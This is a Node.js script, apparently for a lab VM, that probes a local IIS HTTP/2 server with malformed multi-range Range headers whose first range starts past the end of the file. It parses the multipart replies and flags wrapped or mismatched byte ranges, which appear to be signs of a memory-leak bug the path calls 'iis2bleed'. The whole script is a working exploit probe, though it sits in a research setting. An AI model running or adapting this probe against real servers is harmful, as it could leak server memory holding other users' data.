// Local HTTP/2 range probe, run inside the lab VM with node.exe.
const http2 = require('http2');

const HOST = 'https://127.0.0.1:443';
const VEH = '/iis2bleed/vehicle.bin';

function req(session, path, extra = {}) {
  return new Promise((resolve) => {
    const r = session.request({ ':method': 'GET', ':path': path, 'accept-encoding': 'identity', ...extra });
    let status = 0, headers = {};
    const chunks = [];
    r.on('response', (h) => { status = h[':status']; headers = h; });
    r.on('data', (c) => chunks.push(c));
    r.on('end', () => resolve({ status, headers, body: Buffer.concat(chunks) }));
    r.on('error', (e) => resolve({ status: -1, headers: {}, body: Buffer.alloc(0), error: String(e) }));
  });
}

function parseMultipart(body, ct) {
  const m = /boundary=(\S+)/.exec(ct || '');
  if (!m) return null;
  const delim = Buffer.from('--' + m[1]);
  const parts = [];
  for (const raw of splitBuf(body, delim)) {
    let seg = raw;
    if (seg.slice(0, 2).equals(Buffer.from('\r\n'))) seg = seg.slice(2);
    const trimmed = seg.toString('latin1').replace(/[\r\n]/g, '');
    if (!trimmed || /^-*$/.test(trimmed.replace(/[\r\n]/g, ''))) continue;
    if (seg.slice(-2).equals(Buffer.from('\r\n'))) seg = seg.slice(0, -2);
    const sep = seg.indexOf('\r\n\r\n');
    if (sep < 0) continue;
    const head = seg.slice(0, sep).toString('latin1');
    const data = seg.slice(sep + 4);
    const cr = /Content-Range:\s*bytes\s+(\d+)-(\d+)\/(\d+)/i.exec(head);
    parts.push({ range: cr ? [Number(cr[1]), Number(cr[2]), Number(cr[3])] : null, data });
  }
  return parts;
}

function splitBuf(buf, delim) {
  const out = [];
  let pos = 0;
  while (true) {
    const idx = buf.indexOf(delim, pos);
    if (idx < 0) { out.push(buf.slice(pos)); break; }
    out.push(buf.slice(pos, idx));
    pos = idx + delim.length;
  }
  return out;
}

(async () => {
  const session = http2.connect(HOST, { rejectUnauthorized: false });
  session.on('error', (e) => { console.error('session error', e); process.exit(1); });
  const first = await req(session, VEH);
  const vehicle = first.body;
  const size = vehicle.length;
  console.log(`vehicle ${size}B status ${first.status}`);
  await req(session, VEH); await req(session, VEH);

  const specs = [
    `bytes=${size}-,256-`,
    `bytes=${size}-,1024-`,
    `bytes=${size}-,4096-`,
    `bytes=${size}-,16384-`,
    `bytes=${size}-,32768-`,
    `bytes=${size}-,65536-`,
    `bytes=${size}-,0-`,
    `bytes=0-15,${size}-,100-115`,
    `bytes=${size}-,256-,4096-`,
  ];
  for (const spec of specs) {
    const { status, headers, body } = await req(session, VEH, { range: spec });
    const parts = parseMultipart(body, headers['content-type']);
    let line = `[${spec}] ${status}`;
    if (parts) {
      line += ` parts=${parts.length}`;
      for (const p of parts) {
        const [s, e, t] = p.range || [0, 0, 0];
        const wrapped = p.range && e < s;
        const exp = s < size ? vehicle.slice(s, e + 1) : Buffer.alloc(0);
        const match = p.data.equals(exp);
        line += ` | ${s}-${e}/${t} len=${p.data.length}${wrapped ? ' WRAPPED' : ''}${match ? '' : ' MISMATCH'}`;
      }
    } else {
      line += ` single cr=${headers['content-range'] || '-'} len=${body.length}`;
    }
    console.log(line);
  }
  session.close();
})();
